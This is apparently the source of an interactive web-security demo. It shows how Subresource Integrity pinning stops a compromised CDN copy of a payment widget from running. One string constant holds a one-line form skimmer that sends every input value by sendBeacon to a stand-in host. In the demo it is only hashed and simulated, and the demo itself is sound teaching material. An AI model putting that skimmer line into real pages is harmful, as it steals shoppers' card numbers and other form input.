import { wireToggleDemo } from './_demo-utils.js';

const URL_ = 'https://cdn.pay.example/widget@3.2.1.js';
const ORIGINAL = '/* pay-widget 3.2.1 */\nwindow.PayWidget = { mount(el) { el.dataset.ready = "1"; } };\n';
const SKIMMER = 'document.addEventListener("input", (e) => navigator.sendBeacon("https://collect.example", e.target.value));\n';

const b64 = (buf) => btoa(String.fromCharCode(...new Uint8Array(buf)));
const sri = async (text) => 'sha384-' + b64(await crypto.subtle.digest('SHA-384', new TextEncoder().encode(text)));

async function setup(vp, mode) {
  const pinned = await sri(ORIGINAL);
  vp.innerHTML = `
    <label class="dk-flex dk-gap-8 dk-items-center dk-fs-13 dk-ink" style="min-height:40px;">
      <input class="dk-w-20 dk-h-20" type="checkbox" data-hacked> The CDN has been compromised
    </label>
    <pre class="dk-m-t6 dk-p-8-10 dk-border dk-r-8 dk-fs-12 dk-overflow-auto"><code>&lt;script src="${URL_}"${mode === 'fixed' ? `\n  integrity="${pinned.slice(0, 22)}…"\n  crossorigin="anonymous"` : ''}&gt;&lt;/script&gt;</code></pre>
    <button class="dk-btn dk-mt-8" type="button" data-load>Load checkout</button>
    <div class="dk-mt-10" data-checkout></div>
    <div class="dk-mt-8 dk-fs-13 dk-lh-16 dk-ink dk-break-word" data-out role="status"></div>`;

  const $ = (s) => vp.querySelector(s);
  $('[data-load]').addEventListener('click', async () => {
    const served = $('[data-hacked]').checked ? ORIGINAL + SKIMMER : ORIGINAL;
    const got = await sri(served);
    const blocked = mode === 'fixed' && got !== pinned;
    const skimming = !blocked && served !== ORIGINAL;
    $('[data-checkout]').innerHTML = blocked
      ? `<p class="dk-m-0 dk-p-10 dk-border-dashed dk-r-8 dk-fs-13 dk-ink">Card payments are unavailable right now. You can still pay by bank transfer.</p>`
      : `<label class="dk-block dk-fs-13 dk-ink">Card number<input class="dk-block dk-w-full dk-border-box dk-mt-4 dk-min-h-40 dk-p-6-8 dk-border dk-r-6 dk-font-inherit dk-bg dk-ink" data-card inputmode="numeric" autocomplete="off"></label>`;
    let sent = 0;
    const report = () => {
      $('[data-out]').innerHTML = blocked
        ? `Served file hashes to <code>${got.slice(0, 22)}…</code>, not the pinned <code>${pinned.slice(0, 22)}…</code>. <strong class="dk-ok">The browser refuses to run it</strong>, and the page falls back.`
        : skimming
          ? `The script ran. <strong class="dk-bad">Keystrokes sent to collect.example: ${sent}</strong>. Type in the card field. (Nothing leaves this page.)`
          : `Served file matches <code>${got.slice(0, 22)}…</code>. <strong class="dk-ok">Widget ran normally.</strong>`;
    };
    $('[data-card]')?.addEventListener('input', () => { if (skimming) { sent += 1; report(); } });
    report();
  });
}

export function initDemo(root) {
  wireToggleDemo(root, {
    renderBroken: (vp) => { setup(vp, 'broken'); },
    renderFixed: (vp) => { setup(vp, 'fixed'); },
  });
}
